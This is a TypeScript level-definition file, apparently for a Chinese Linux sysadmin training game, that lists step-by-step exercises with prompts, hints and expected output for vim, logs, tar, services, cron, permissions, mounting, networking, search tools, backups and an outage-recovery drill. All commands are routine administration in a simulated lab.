    { id: "cd-dash", title: "快速切换回上一个目录", prompt: "在两个目录之间快速来回：先进 projects，再用 cd - 跳回来。", check: "第二次回显跳回 /home/student（- 代表上一个目录）", hint: "cd projects → cd -", command: "cd -", action: "cd-dash" },
    { id: "ln-s", title: "创建软链接", prompt: "给 documents/notes.txt 在家目录建一个软链接 quick-notes（快捷方式，删链接不影响原文件）。", check: "命令静默；ls -l quick-notes 显示箭头指向 documents/notes.txt", hint: "ln -s documents/notes.txt quick-notes", command: "ln -s documents/notes.txt quick-notes", action: "ln-s", outcome: { kind: "symlink" as const, path: "quick-notes", target: "documents/notes.txt" } },
    { id: "cat-n", title: "带行号查看文件", prompt: "带行号读 /etc/hosts，方便对照行位置。", check: "三行都带行号，第 2 行是 127.0.1.1 ops-lab-linux", hint: "cat -n /etc/hosts", command: "cat -n /etc/hosts", action: "cat-n", outcome: {"kind":"output","lines":3,"contains":["1  127.0.0.1","3  ::1"]} },
  ]},
  { id: 10, title: "vim 编辑器", subtitle: "服务器上没有记事本，vim 是你唯一的编辑器。掌握它，你就能修改任何配置文件。", difficulty: 4, icon: "▣", steps: [
    { id: "vim-open", title: "打开 vim", prompt: "用 vim 在家目录打开（新建）diary.txt —— 就放在 ~ 下面。", check: "编辑器打开，左侧一列 ~，底部提示 diary.txt [New File]", hint: "vim diary.txt", command: "vim diary.txt", action: "vim" },
    { id: "vim-done", title: "保存退出", prompt: "在 vim 里保存并退出：先按 i 进入插入模式，随便敲几行内容（比如今天的运维日记），按 Esc 退出插入，再输 :wq 保存退出 —— 你敲的字会真的存进文件。", check: "回到底部提示符；cat diary.txt 能看到你刚才敲的内容", hint: ":wq", command: ":wq", action: "vim-save", outcome: { kind: "file" as const, path: "diary.txt" } },
  ]},
  { id: 11, title: "日志查看", subtitle: "线上出故障时，日志是唯一的线索。less 分页看大文件，tail -f 实时追踪新日志。", difficulty: 3, icon: "▥", steps: [
    { id: "less", title: "分页查看大文件", prompt: "系统日志在 /var/log/syslog（好几 MB）。用分页器 less 打开它，底部会显示 (END)。", check: "打完 5 行日志后停在 (END)", hint: "less /var/log/syslog", command: "less /var/log/syslog", action: "less", outcome: {"kind":"output","contains":["Sep 10 08:00:01","(END)"]} },
    { id: "tail-f", title: "实时追踪日志", prompt: "还是 /var/log/syslog：用 tail -f 实时跟踪新增的行（不用按 Ctrl+C，跑下一条命令就继续）。", check: "多出两行 INFO nginx 日志，末尾提示 ^C 可退出", hint: "tail -f /var/log/syslog", command: "tail -f /var/log/syslog", action: "tail-f", outcome: {"kind":"output","contains":["Sep 10 08:10:15","listening on port 80"]} },
  ]},
  { id: 12, title: "打包压缩", subtitle: "备份、迁移、发布都离不开 tar。记住口诀：压缩 tar -zcvf，解压 tar -zxvf。", difficulty: 4, icon: "▦", steps: [
    { id: "tar-c", title: "打包压缩目录", prompt: "把 documents 目录打包压缩成 docs.tar.gz。", check: "列出 3 项：documents 及里面的 notes.txt、hello.txt", hint: "tar -zcvf docs.tar.gz documents", command: "tar -zcvf docs.tar.gz documents", action: "tar-create", outcome: { kind: "file" as const, path: "docs.tar.gz" } },
    { id: "tar-x", title: "解压文件", prompt: "把家目录刚打出来的 docs.tar.gz 解压到 /tmp（-C 指定目标目录），验证包没坏。", check: "同样列出 3 项，说明解压还原成功", hint: "tar -zxvf docs.tar.gz -C /tmp", command: "tar -zxvf docs.tar.gz -C /tmp", action: "tar-extract", outcome: { kind: "dir" as const, path: "/tmp/documents" } },
  ]},
  { id: 13, title: "系统监控", subtitle: "服务器卡了？磁盘满了？进程挂了？用 df、ps、top 摸清系统状态。", difficulty: 4, icon: "◌", steps: [
    { id: "df", title: "检查磁盘空间", prompt: "看磁盘空间和挂载点，注意 Use% 已经到 90% 的 /data。", check: "两行：/dev/sda1 挂在 / 用了 26%，/dev/sdb1 挂在 /data 用了 90%", hint: "df -h", command: "df -h", action: "df", outcome: {"kind":"output","contains":["Filesystem","/data","90%"]} },
    { id: "ps", title: "查看系统进程", prompt: "看当前所有进程：PID、CPU 和内存占用、启动命令。", check: "五行进程，含 init / kthreadd / cron / sshd / -bash", hint: "ps aux", command: "ps aux", action: "ps", outcome: {"kind":"output","contains":["PID","/sbin/init"]} },
    { id: "top", title: "实时监控系统", prompt: "打开进程仪表盘，看负载和 CPU、内存占用。", check: "含 load average、%Cpu(s) 和 5 行进程表，底部提示 q to quit、Shift+P 按 CPU 排序", hint: "top", command: "top", action: "top", outcome: {"kind":"output","contains":["load average","%Cpu(s)"]} },
  ]},
  { id: 14, title: "服务管理", subtitle: "systemctl 是管理服务的瑞士军刀。crontab 让任务自动定时执行。", difficulty: 5, icon: "⚙", steps: [
    { id: "svc-status", title: "查看服务状态", prompt: "先看 nginx 服务现在是死是活。", check: "Active 一行显示 inactive (dead)，服务还没起来", hint: "systemctl status nginx", command: "systemctl status nginx", action: "service-status", outcome: {"kind":"output","contains":["nginx.service","Active:"]} },
    { id: "svc-start", title: "启动服务", prompt: "用 systemctl 启动 nginx（要 root 权限，所以带 sudo）。", check: "命令静默；systemctl status nginx 的 Active 变成 active (running)", hint: "sudo systemctl start nginx", command: "sudo systemctl start nginx", action: "service-start", outcome: {"kind":"service","name":"nginx","status":"Running"} },
    { id: "svc-enable", title: "设置开机自启", prompt: "设成开机自启，重启之后服务也能自己起来。", check: "回一行 Created symlink ... nginx.service（真机就是这么打印的）", hint: "sudo systemctl enable nginx", command: "sudo systemctl enable nginx", action: "service-enable", outcome: {"kind":"output","contains":"multi-user.target.wants/nginx.service"} },
    { id: "cron-l", title: "查看定时任务", prompt: "看当前用户有哪些定时任务。", check: "回一行 */5 * * * * /usr/local/bin/check-disk.sh", hint: "crontab -l", command: "crontab -l", action: "crontab-list", outcome: {"kind":"output","contains":"check-disk.sh"} },
  ]},
  { id: 15, title: "环境变量", subtitle: "环境变量是 shell 的全局配置。PATH 决定了去哪找命令，HOME 是你的家目录。", difficulty: 3, icon: "🔧", steps: [
    { id: "env", title: "查看环境变量", prompt: "把所有环境变量列出来，重点看 HOME、PATH、USER。", check: "十行 KEY=VALUE，其中 HOME=/home/student、USER=student", hint: "env", command: "env", action: "env", outcome: {"kind":"output","contains":["PATH=","HOSTNAME=ops-lab-linux"]} },
    { id: "export", title: "设置环境变量", prompt: "自己定义并导出一个变量（只对当前会话有效）。", check: "命令静默；echo $MY_VAR 能打印 hello", hint: "export MY_VAR=hello", command: "export MY_VAR=hello", action: "export", outcome: {"kind":"env","key":"MY_VAR","value":"hello"} },
    { id: "source", title: "重新加载配置", prompt: "重新加载 ~/.bashrc，让文件里的配置在当前会话生效。", check: "终端没有输出；时间线会告诉你 HISTSIZE / PS1 / EDITOR / VISUAL 已经从文件里读进来了", hint: "source ~/.bashrc", command: "source ~/.bashrc", action: "source", outcome: {"kind":"env","key":"EDITOR","value":"vim"} },
  ]},
  { id: 16, title: "目录结构", subtitle: "Linux 的每个目录都有特定用途。了解它们，你就知道配置在哪、日志在哪、程序在哪。", difficulty: 3, icon: "🌳", steps: [
    { id: "cd-root", title: "进入根目录", prompt: "切到根目录 /，看 Linux 的目录树长什么样。", check: "命令静默；pwd 显示 /", hint: "cd /", command: "cd /", action: "cd", outcome: {"kind":"cwd","path":"/"} },
    { id: "ls-root", title: "查看根目录结构", prompt: "列出根目录下的顶层目录。", check: "18 个目录：bin/ boot/ data/ dev/ etc/ home/ lib/ media/ mnt/ opt/ proc/ root/ run/ sbin/ sys/ tmp/ usr/ var/", hint: "ls", command: "ls", action: "ls", outcome: {"kind":"output","contains":["etc/","var/","usr/"]} },
    { id: "cat-os", title: "查看系统版本", prompt: "发行版信息记录在 /etc/os-release。用 cat 读它，确认这台机器的发行版。", check: "PRETTY_NAME 一行写着 Ubuntu 22.04.3 LTS，VERSION_CODENAME 是 jammy", hint: "cat /etc/os-release", command: "cat /etc/os-release", action: "cat", outcome: {"kind":"output","contains":["PRETTY_NAME","Ubuntu 22.04.3 LTS"]} },
    { id: "cd-home", title: "回到家", prompt: "回到自己的家目录收尾。", check: "命令静默；pwd 回到 /home/student", hint: "cd ~", command: "cd ~", action: "cd" },
  ]},
  // ── Phase 3: 高级操作 (17-24) ──
  { id: 17, title: "用户与权限", subtitle: "su / sudo / chown —— 多用户系统的权限博弈。", difficulty: 4, icon: "👤", steps: [
    { id: "su", title: "切换到 root 用户", prompt: "用 su 临时切换成 root：改所有者这种事只有 root 做得到。提示符会在你输完密码后变样。密码：linuxquest", check: "提示符结尾从 $ 变成 #；whoami 回一行 root", hint: "su", command: "su", action: "su", outcome: {"kind":"user","name":"root"} },
    { id: "chown", title: "修改文件所有者", prompt: "把 documents/hello.txt 的所有者从 student 改成 root。改之前先 ls -l documents/hello.txt 记住现在是谁的；上一步之所以要 su，就是因为普通用户改所有者会被拒绝。", check: "终端没有输出＝改成功（真机 chown 不打印任何东西）；再 ls -l documents/hello.txt，所有者那一列已经从 student 变成 root", hint: "chown root documents/hello.txt", command: "chown root documents/hello.txt", action: "chown", outcome: { kind: "owner" as const, path: "documents/hello.txt", user: "root" } },
    { id: "exit", title: "退出 root", prompt: "用 exit 退回 student 身份；长期挂在 root 下是运维大忌。退回来之后再敲一次刚才那条 chown，亲眼看它被拒绝。", check: "提示符从 # 变回 $，whoami 又显示 student；chown root documents/hello.txt 报 chown: Operation not permitted（改成别的账号必须 root）", hint: "exit", command: "exit", action: "exit", outcome: {"kind":"user","name":"student"} },
  ]},
  { id: 18, title: "挂载管理", subtitle: "mount / umount / df —— 管理磁盘设备和挂载点。", difficulty: 4, icon: "💾", steps: [
    { id: "mount-list", title: "查看当前挂载表", prompt: "先看清现在有哪些设备挂在哪里，记住此刻还没有 U 盘", check: "输出里能看到 /dev/sda1 挂在 /、/dev/sdb1 挂在 /data", hint: "mount", command: "mount", action: "mount-list", outcome: {"kind":"output","contains":["/dev/sda1 on /","ext4"]} },
    { id: "mount-usb", title: "挂载 USB 设备", prompt: "U 盘设备是 /dev/sdc1，挂载点用现成的 /mnt/usb。用 sudo mount 把设备挂上去（挂载需要 root 权限）", check: "命令返回后 ls /mnt/usb 能看到 photo.jpg、backup.zip", hint: "sudo mount /dev/sdc1 /mnt/usb", command: "sudo mount /dev/sdc1 /mnt/usb", action: "mount", outcome: {"kind":"mounted","path":"/mnt/usb","device":"/dev/sdc1"} },
    { id: "df-h", title: "查看挂载后的磁盘空间", prompt: "再用 df -h 确认挂载表真的多了一行", check: "/mnt/usb 出现在 df -h 输出里，容量和 U 盘一致", hint: "df -h", command: "df -h", action: "df", outcome: {"kind":"output","contains":"/mnt/usb"} },
  ]},
  { id: 19, title: "系统信息大全", subtitle: "uname / lscpu / lsblk / free —— 全面了解服务器硬件。", difficulty: 3, icon: "📊", steps: [
    { id: "uname", title: "查看内核信息", prompt: "读一下这台机器的内核版本和架构，装软件、编译程序前都要先确认", check: "输出里能看到内核版本号（如 5.15.0）和 x86_64", hint: "uname -a", command: "uname -a", action: "uname", outcome: {"kind":"output","contains":["Linux","5.15.0-generic"]} },
    { id: "lscpu", title: "查看 CPU 信息", prompt: "看 CPU 型号、核心数和主频，判断这台机器能扛多少并发", check: "输出里能看到 Architecture、CPU(s) 核心数和型号名", hint: "lscpu", command: "lscpu", action: "lscpu", outcome: {"kind":"output","contains":["Architecture:","Model name:"]} },
    { id: "free", title: "查看内存使用", prompt: "看内存和 swap 的占用，-h 让数字变成 GB/MB 更好读", check: "Mem 行显示 total/used/free，后面还有 Swap 行", hint: "free -h", command: "free -h", action: "free", outcome: {"kind":"output","contains":["Mem:","Swap:"]} },
    { id: "lsblk", title: "查看块设备", prompt: "用树状结构看清磁盘和分区的关系：哪块盘上分了几块分区", check: "以 sda/sdb 为根的树状列表，每块分区带容量和挂载点", hint: "lsblk", command: "lsblk", action: "lsblk", outcome: {"kind":"output","contains":["MOUNTPOINT","/data"]} },
  ]},
  { id: 20, title: "网络诊断", subtitle: "ip / ss / ping —— 排查网络问题的三板斧。", difficulty: 4, icon: "🌐", steps: [
    { id: "ip-addr", title: "查看 IP 地址", prompt: "查出这台机器自己的 IP 地址 —— 排查网络问题的第一步", check: "eth0 上有 inet 192.168.1.100/24，另外还有 lo 回环地址", hint: "ip addr", command: "ip addr", action: "ip", outcome: {"kind":"output","contains":["inet 192.168.1.100","eth0"]} },
    { id: "ss", title: "查看监听端口", prompt: "看哪些端口正在被监听，判断服务是否真的在对外开放", check: "列出 22、80、5432 等 LISTEN 状态的端口和对应进程", hint: "ss -tulnp", command: "ss -tulnp", action: "ss-listen", outcome: {"kind":"output","contains":["LISTEN","0.0.0.0:80"]} },
    { id: "hostname", title: "查看主机名", prompt: "查看主机名和操作系统信息，确认自己登录的是哪一台机器", check: "显示 Static hostname、Operating System 等字段", hint: "hostnamectl", command: "hostnamectl", action: "hostnamectl", outcome: {"kind":"output","contains":["Static hostname","ops-lab"]} },
  ]},
  { id: 21, title: "find 进阶", subtitle: "find 不止按名字搜 —— 按大小、类型、用户、权限组合搜索。", difficulty: 4, icon: "🔍", steps: [
    { id: "find-user", title: "查找 student 拥有的文件", prompt: "找出 /home 下所有属于 student 的文件（权限审计和离职交接常用）", check: "列出一串路径，都是 /home/student 下的文件", hint: "find /home -user student", command: "find /home -user student", action: "find", outcome: {"kind":"output","contains":["/home/student/documents","/home/student/downloads/game.sh"]} },
    { id: "find-type", title: "只查找目录", prompt: "在 /home/student 下找，但这次只要目录不要文件 —— 用 -type d 过滤", check: "结果里每一项都是目录，没有 hello.txt 这类普通文件", hint: "find /home/student -type d", command: "find /home/student -type d", action: "find", outcome: {"kind":"output","lines":6,"contains":["/home/student/projects/app","/home/student/desktop"]} },
    { id: "find-size", title: "查找大文件", prompt: "找出 /var 下超过 1MB 的文件，定位磁盘占用大户", check: "结果都是日志、缓存这类大文件，小文件不会出现", hint: "find /var -size +1M", command: "find /var -size +1M", action: "find", outcome: {"kind":"output","contains":"/var/log/journal/system.journal"} },
  ]},
  { id: 22, title: "grep 进阶", subtitle: "grep -r 递归搜索、-n 行号、-c 计数、-v 反选。", difficulty: 4, icon: "🔎", steps: [
    { id: "grep-r", title: "递归搜索 /var/log", prompt: "在整个 /var/log 目录树里递归搜 error，不用一个个文件去打开", check: "输出每行前面带文件名，标明这条 error 来自哪个日志", hint: "grep -r 'error' /var/log/", command: "grep -r 'error' /var/log/", action: "grep", outcome: {"kind":"output","contains":["error.log:","connect() failed"]} },
    { id: "grep-n", title: "显示行号", prompt: "带行号搜索 /etc/passwd 里的 student；报错说第 N 行有问题时，你就知道去哪儿看", check: "输出形如 12:student:x:1000:1000，行号和内容一起显示", hint: "grep -n 'student' /etc/passwd", command: "grep -n 'student' /etc/passwd", action: "grep", outcome: {"kind":"output","contains":"2:student:x:1000"} },
    { id: "grep-v", title: "反选过滤", prompt: "反过来用：把 /etc/hosts 里以 # 开头的注释行全部排除，只看有效配置", check: "输出里没有任何 # 开头的行，只剩真实的解析记录", hint: "grep -v '#' /etc/hosts", command: "grep -v '#' /etc/hosts", action: "grep-v", outcome: {"kind":"output","lines":3,"contains":"127.0.0.1"} },
  ]},
  { id: 23, title: "文本三剑客", subtitle: "wc / sort / uniq —— 统计、排序、去重三连。", difficulty: 3, icon: "📐", steps: [
    { id: "wc", title: "统计文件行数", prompt: "认证日志 /var/log/auth.log 有多大？先用 wc -l 数一数它有多少行，再决定怎么看", check: "输出形如 7 /var/log/auth.log，前一个数字是行数", hint: "wc -l /var/log/auth.log", command: "wc -l /var/log/auth.log", action: "wc", outcome: {"kind":"output","contains":"7 /var/log/auth.log"} },
    { id: "sort", title: "排序输出", prompt: "把 /etc/passwd 按行排序输出；去重之前必须先排序", check: "输出里的行已经按字典序排列好", hint: "cat /etc/passwd | sort", command: "cat /etc/passwd | sort", action: "sort", outcome: {"kind":"output","lines":3,"contains":["root:x:0:0","www-data"]} },
    { id: "uniq", title: "去重统计", prompt: "把 /var/log/auth.log 排序后去重，看看哪些记录在重复出现", check: "相同的行只保留一条，结果行数比原始文件少", hint: "cat /var/log/auth.log | sort | uniq", command: "cat /var/log/auth.log | sort | uniq", action: "uniq", outcome: {"kind":"output","lines":6,"contains":"Accepted publickey"} },
  ]},
  { id: 24, title: "进程管理", subtitle: "ps / top / kill —— 查看、监控、终止进程。", difficulty: 4, icon: "⚙", steps: [
    { id: "ps-aux", title: "查看所有进程", prompt: "列出系统里所有进程，重点看 USER、PID、%CPU、%MEM 四列", check: "表格里能看到 nginx、sshd、postgres 等进程及其资源占用", hint: "ps aux", command: "ps aux", action: "ps", outcome: {"kind":"output","contains":["PID","%CPU","/sbin/init"]} },
    { id: "top-c", title: "top -c 查看完整命令", prompt: "用 top -c 看完整命令行 —— 默认只显示被截断的进程名，定位不到具体服务", check: "COMMAND 列显示完整命令行，而不是截断的短名", hint: "top -c", command: "top -c", action: "top", outcome: {"kind":"output","contains":"/sbin/init"} },
    { id: "ps-sort", title: "按 CPU 排序", prompt: "按 CPU 占用从高到低排序，一眼看出谁在吃 CPU", check: "列表第一行的 %CPU 最大，往下依次递减", hint: "ps aux --sort=-%cpu", command: "ps aux --sort=-%cpu", action: "ps" },
  ]},

  // ── Phase 4: 专家级 (25-29) ──
  { id: 25, title: "定时任务进阶", subtitle: "crontab -e 编辑、/etc/cron.d/ 系统级定时任务。", difficulty: 5, icon: "⏰", steps: [
    { id: "cron-e", title: "编辑定时任务", prompt: "给自己加一条工作日早 9 点执行的巡检任务：编辑计划表，把这一行加在末尾（按 i 进插入模式敲这一行，Esc 后 :wq 安装）。", check: "输出 crontab: installing new crontab，再用 crontab -l 能看到 0 9 * * 1-5 那一行", hint: "crontab -e，插入模式敲：0 9 * * 1-5 /usr/local/bin/daily-check.sh", command: "crontab -e", action: "vim", vimAppend: "0 9 * * 1-5 /usr/local/bin/daily-check.sh", outcome: {"kind":"output","contains":"installing new crontab"} },
    { id: "cron-d", title: "查看系统级定时任务", prompt: "系统级定时任务放在 /etc/cron.d/ 目录（和用户级的 crontab 不是同一个地方）。用 ls 看看里面有什么", check: "列出 /etc/cron.d 目录下的定时任务文件", hint: "ls /etc/cron.d/", command: "ls /etc/cron.d/", action: "ls", outcome: {"kind":"output","contains":"sysstat","exact":true} },
    { id: "cat-cron", title: "查看 sysstat 定时任务", prompt: "打开 /etc/cron.d/ 里的 sysstat，看懂它的时间字段怎么写", check: "看懂 */10 * * * * 表示每 10 分钟执行一次", hint: "cat /etc/cron.d/sysstat", command: "cat /etc/cron.d/sysstat", action: "cat", outcome: {"kind":"output","lines":1,"contains":"/usr/lib/sysstat/sa1"} },
  ]},
  { id: 26, title: "配置文件管理", subtitle: "etc 下的配置文件是系统的心脏 —— 修改前一定要备份。", difficulty: 4, icon: "📄", steps: [
    { id: "cat-hostname", title: "查看主机名配置", prompt: "主机名配置在 /etc/hostname。用 cat 读它 —— 给服务器改名就是改这个文件", check: "输出的就是这台机器的主机名（如 ops-lab）", hint: "cat /etc/hostname", command: "cat /etc/hostname", action: "cat", outcome: {"kind":"output","lines":1,"contains":"ops-lab-linux","exact":true} },
    { id: "cat-hosts", title: "查看 hosts 文件", prompt: "看 /etc/hosts：本机的域名解析表，改这里可以把域名临时指向别的 IP", check: "看到 127.0.0.1 localhost 之类的解析记录", hint: "cat /etc/hosts", command: "cat /etc/hosts", action: "cat", outcome: {"kind":"output","lines":3,"contains":["127.0.0.1","ops-lab-linux"]} },
    { id: "cat-resolv", title: "查看 DNS 配置", prompt: "DNS 配置在 /etc/resolv.conf。用 cat 看这台机器去问哪个 DNS 服务器要域名解析", check: "看到 nameserver 后面跟的 DNS 地址", hint: "cat /etc/resolv.conf", command: "cat /etc/resolv.conf", action: "cat", outcome: {"kind":"output","contains":"nameserver 8.8.8.8"} },
    { id: "cp-etc", title: "备份 hosts 文件", prompt: "改配置之前的标准动作：把 /etc/hosts 备份成家目录下的 hosts.backup", check: "ls 家目录能看到 hosts.backup", hint: "cp /etc/hosts ~/hosts.backup", command: "cp /etc/hosts ~/hosts.backup", action: "cp", outcome: { kind: "same" as const, src: "/etc/hosts", dst: "hosts.backup" } },
  ]},
  { id: 27, title: "符号链接与硬链接", subtitle: "ln -s 软链接（快捷方式）vs ln 硬链接（别名）。", difficulty: 4, icon: "🔗", steps: [
    { id: "ln-s", title: "创建软链接", prompt: "给 /etc/hosts 建一个软链接放在家目录，以后改配置不用记长路径", check: "家目录里出现 hosts-link，它指向 /etc/hosts", hint: "ln -s /etc/hosts ~/hosts-link", command: "ln -s /etc/hosts ~/hosts-link", action: "ln-s", outcome: { kind: "symlink" as const, path: "hosts-link", target: "/etc/hosts" } },
    { id: "ls-link", title: "查看链接指向", prompt: "确认这个链接到底指向哪儿 —— 软链接要能看到箭头", check: "输出里出现 hosts-link -> /etc/hosts", hint: "ls -la ~/hosts-link", command: "ls -la ~/hosts-link", action: "ls-long", outcome: {"kind":"output","contains":"hosts-link -> /etc/hosts"} },
    { id: "cat-link", title: "通过链接读取文件", prompt: "通过链接读文件，验证它读的其实就是目标文件", check: "输出内容和 cat /etc/hosts 完全一样", hint: "cat ~/hosts-link", command: "cat ~/hosts-link", action: "cat", outcome: {"kind":"output","contains":["127.0.0.1","ops-lab-linux"]} },
  ]},
  { id: 28, title: "日志分析实战", subtitle: "结合 grep、tail、wc 分析真实的 nginx 日志。", difficulty: 5, icon: "📋", steps: [
    { id: "tail-access", title: "查看最近 5 条访问日志", prompt: "nginx 的访问日志在 /var/log/nginx/access.log。先用 tail 看最近 5 条，了解正常请求长什么样", check: "输出 5 行访问记录，含 IP、请求路径和状态码", hint: "tail -n 5 /var/log/nginx/access.log", command: "tail -n 5 /var/log/nginx/access.log", action: "tail", outcome: {"kind":"output","lines":5,"contains":"POST /login"} },
    { id: "grep-401", title: "查找登录失败记录", prompt: "在 /var/log/nginx/access.log 里 grep 401，找出未授权记录 —— 可能有人在试探登录接口", check: "输出里每行都含 401，都是失败的访问", hint: "grep 401 /var/log/nginx/access.log", command: "grep 401 /var/log/nginx/access.log", action: "grep", outcome: {"kind":"output","lines":1,"contains":"401 154"} },
    { id: "wc-count", title: "统计访问次数", prompt: "用 wc -l 统计 /var/log/nginx/access.log 一共多少行，换算成这天的访问量", check: "输出一个总行数，如 1206 /var/log/nginx/access.log", hint: "wc -l /var/log/nginx/access.log", command: "wc -l /var/log/nginx/access.log", action: "wc", outcome: {"kind":"output","contains":"5 /var/log/nginx/access.log"} },
    { id: "grep-error", title: "查找错误日志", prompt: "nginx 的错误日志在 /var/log/nginx/error.log。用 grep 看看里面有哪些 error，定位服务端异常", check: "输出 nginx 的报错行（如 connect() failed）", hint: "grep error /var/log/nginx/error.log", command: "grep error /var/log/nginx/error.log", action: "grep", outcome: {"kind":"output","lines":2,"contains":"[error]"} },
  ]},
  { id: 29, title: "备份与恢复", subtitle: "tar + find + cron 组合：自动化备份的完整方案。", difficulty: 5, icon: "💿", steps: [
    { id: "tar-etc", title: "备份 /etc 配置目录", prompt: "把整个 /etc 配置目录打包压缩到 /tmp —— 改坏配置时的救命备份", check: "生成 /tmp/etc-backup.tar.gz，打包过程逐行列出了文件", hint: "tar -zcvf /tmp/etc-backup.tar.gz /etc", command: "tar -zcvf /tmp/etc-backup.tar.gz /etc", action: "tar-create", outcome: { kind: "all" as const, of: [{ kind: "file", path: "/tmp/etc-backup.tar.gz" }, { kind: "output", contains: ["/etc/nginx/nginx.conf", "/etc/passwd"] }] } },
    { id: "tar-home", title: "备份 student 家目录", prompt: "再把家目录 /home/student 打包成 /tmp/home-backup.tar.gz，保证数据和配置都有退路", check: "生成 /tmp/home-backup.tar.gz", hint: "tar -zcvf /tmp/home-backup.tar.gz /home/student", command: "tar -zcvf /tmp/home-backup.tar.gz /home/student", action: "tar-create", outcome: { kind: "all" as const, of: [{ kind: "file", path: "/tmp/home-backup.tar.gz" }, { kind: "output", contains: ["/home/student/documents/notes.txt", "/home/student/.bashrc"] }] } },
    { id: "ls-tmp", title: "查看备份文件", prompt: "用通配符一次列出 /tmp 下所有 .tar.gz，确认两个备份都在", check: "列出 etc-backup.tar.gz 和 home-backup.tar.gz 及各自大小", hint: "ls -lh /tmp/*.tar.gz", command: "ls -lh /tmp/*.tar.gz", action: "ls-long", outcome: {"kind":"output","contains":["etc-backup.tar.gz","home-backup.tar.gz"]} },
    { id: "cron-backup", title: "添加定时备份任务", prompt: "最后把它变成自动化：加一条每周日凌晨 3 点跑的备份任务（按 i 进插入模式敲这一行，Esc 后 :wq 安装）。", check: "输出 crontab: installing new crontab，计划表里出现 0 3 * * 0 那一行备份任务", hint: "crontab -e，插入模式敲：0 3 * * 0 /usr/local/bin/backup.sh", command: "crontab -e", action: "vim", vimAppend: "0 3 * * 0 /usr/local/bin/backup.sh", outcome: {"kind":"output","contains":"installing new crontab"} },
  ]},

  // ── Phase 5: 终极考核 (30) ──
  { id: 30, title: "终极考核", subtitle: "📡 凌晨 3 点告警：磁盘爆了、网站打不开！用全部技能救活这台服务器！", difficulty: 5, icon: "🚒", steps: [
    { id: "df-check", title: "🚨 第一步：查看磁盘，确认告警", prompt: "告警说磁盘要满了 —— 先确认到底是哪块分区告急", check: "/data 分区使用率约 90%，其余分区正常", hint: "df -h", command: "df -h", action: "df", outcome: {"kind":"output","contains":["Filesystem","90%","/data"]} },
    { id: "find-large", title: "🚨 第二步：找出大文件", prompt: "找出 /var 下超过 100MB 的文件，锁定磁盘占用大户", check: "列出体积超过 100M 的文件路径", hint: "find /var -size +100M", command: "find /var -size +100M", action: "find", outcome: {"kind":"output","contains":"system.journal"} },
    { id: "svc-check", title: "🚨 第三步：检查 nginx 状态", prompt: "网站打不开，先看 nginx 服务是死是活", check: "状态显示 inactive (dead)，服务确实挂了", hint: "systemctl status nginx", command: "systemctl status nginx", action: "service-status", outcome: {"kind":"output","contains":["nginx.service","Active:"]} },
    { id: "svc-restart", title: "🚨 第四步：重启 nginx", prompt: "把 nginx 拉起来（这一步要 root 权限）", check: "命令返回后状态变成 active (running)", hint: "sudo systemctl restart nginx", command: "sudo systemctl restart nginx", action: "service-start", outcome: {"kind":"service","name":"nginx","status":"Running"} },
    { id: "log-check", title: "🟡 第五步：检查错误日志", prompt: "服务起来了也要看日志：用 tail 看 /var/log/nginx/error.log 的最后 10 行，弄清它刚才为什么挂", check: "错误日志末尾能看到具体原因（如 no space left on device）", hint: "tail -n 10 /var/log/nginx/error.log", command: "tail -n 10 /var/log/nginx/error.log", action: "tail", outcome: {"kind":"output","contains":["[error]","connect() failed"]} },
    { id: "tar-backup", title: "🟡 第六步：备份 /etc 配置", prompt: "抢修期间先把 /etc 整个目录打包成 /tmp/etc-backup.tar.gz，避免二次事故", check: "生成 /tmp/etc-backup.tar.gz", hint: "tar -zcvf /tmp/etc-backup.tar.gz /etc", command: "tar -zcvf /tmp/etc-backup.tar.gz /etc", action: "tar-create", outcome: { kind: "all" as const, of: [{ kind: "file", path: "/tmp/etc-backup.tar.gz" }, { kind: "output", contains: ["/etc/nginx/nginx.conf", "/etc/passwd"] }] } },
    { id: "ps-verify", title: "🟢 第七步：确认进程正常", prompt: "用管道确认 nginx 进程真起来了，而不是只看服务状态", check: "输出里能看到 nginx 的 master / worker 进程", hint: "ps aux | grep nginx", command: "ps aux | grep nginx", action: "pipe-grep", outcome: {"kind":"output","contains":["nginx: master process","nginx: worker process"]} },
    { id: "cron-auto", title: "🟢 第八步：添加自动巡检", prompt: "收尾：加一条每 10 分钟跑一次的巡检，让系统自己盯着服务和磁盘（按 i 进插入模式敲这一行，Esc 后 :wq 安装）。", check: "输出 crontab: installing new crontab，计划表里出现 */10 * * * * 那一行", hint: "crontab -e，插入模式敲：*/10 * * * * /usr/local/bin/health-check.sh", command: "crontab -e", action: "vim", vimAppend: "*/10 * * * * /usr/local/bin/health-check.sh", outcome: {"kind":"output","contains":"installing new crontab"} },
  ]},

  // ── Phase 6: 实战场景 (31-36) ──
  // 这六关都是「带着情绪的真事」：每一步都能被结果验证（文件/输出/服务状态），
  // 只要能拿到那个结果，用什么写法都算过关。
  { id: 31, title: "入职第一天", subtitle: "🎒 入职第一天，运维老王把生产服务器的登录方式发给你，只留了一句「先自己摸熟，别乱动」。你手心有点出汗。", difficulty: 2, icon: "🎒", steps: [
    { id: "whereami", title: "🔵 第一步：确认自己站在哪", prompt: "生产环境的第一条纪律：动手之前先搞清楚自己在哪。打印当前工作目录。", check: "输出 /home/student —— 你落在自己的家目录里", hint: "pwd", command: "pwd", action: "pwd", outcome: {"kind":"output","contains":"/home/student","exact":true} },
    { id: "uptime", title: "🔵 第二步：这台机器累不累", prompt: "先看它开机多久、平均负载多少 —— 负载高说明机器正被压着，这时候千万别乱动。", check: "输出里能看到 up 后面跟开机时长，以及 load average 三个数字", hint: "uptime", command: "uptime", action: "uptime", outcome: {"kind":"output","contains":["load average","up "]}, },
    { id: "disk-check", title: "🔵 第三步：磁盘还剩多少", prompt: "磁盘满是运维第一大坑。用它看看每块分区的容量和使用率。", check: "表格里能看到每块分区的容量、已用和挂载点，/data 已经用到 90%", hint: "df -h", command: "df -h", action: "df", outcome: {"kind":"output","contains":["Filesystem","Use%","/data"]}, },
    { id: "ls-all", title: "🔵 第四步：看清家里藏着什么", prompt: "列出家目录的全部内容 —— 注意带上隐藏文件，.bashrc 这类配置就藏在里面。", check: "输出里能看到 .bashrc、documents、downloads 等条目", hint: "ls -a", command: "ls -a", action: "ls", outcome: {"kind":"output","contains":".bashrc"}, },
    { id: "read-notes", title: "🟡 第五步：读前任留下的交接文档", prompt: "documents 里有一份前任运维留下的笔记。用 cat 把它整篇读一遍，这是你最该先看的东西。", check: "读出这份 Ops Onboarding Notes 的完整内容，末尾写着 Progress: in progress", hint: "cat documents/notes.txt", command: "cat documents/notes.txt", action: "cat", outcome: {"kind":"output","contains":["Ops Onboarding Notes","Progress: in progress"]}, },
